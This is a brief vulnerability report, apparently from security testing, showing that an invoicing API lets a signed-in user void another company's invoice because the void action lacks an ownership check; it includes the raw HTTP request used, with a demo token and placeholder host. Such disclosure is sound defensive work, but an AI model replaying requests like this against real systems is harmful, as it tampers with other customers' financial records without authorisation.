# Can void other companies' invoices

The void action has the same missing ownership check as viewing. Signed in as my account I voided invoice 1042, which belongs to someone else. It now shows status "void" for them.

```
POST /t/{{TENANT}}/api/invoices/1042/void HTTP/1.1
Host: {{DEMO_HOST}}
Authorization: Bearer ldg_demo_adaeze_7f3k9q
Content-Length: 0

```

This lets anyone cancel any customer's receivables.
